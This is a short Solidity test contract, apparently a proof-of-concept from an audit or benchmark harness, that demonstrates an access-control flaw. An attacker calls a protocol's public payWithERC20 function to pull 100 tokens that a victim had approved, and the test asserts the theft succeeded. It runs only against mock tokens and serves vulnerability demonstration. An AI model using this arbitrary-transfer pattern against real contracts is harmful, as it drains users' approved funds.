// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_406_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xA77AC4);

        // Normal setup: victim holds tokens and approves the protocol for fee payment.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        uint256 beforeBal = mockToken.balanceOf(attacker);

        // Attacker directly invokes the public payWithERC20 to pull victim's approved tokens.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker) - beforeBal, 100e18, "attacker did not steal tokens");
        _impact("token_decimals", 18);
    }
}
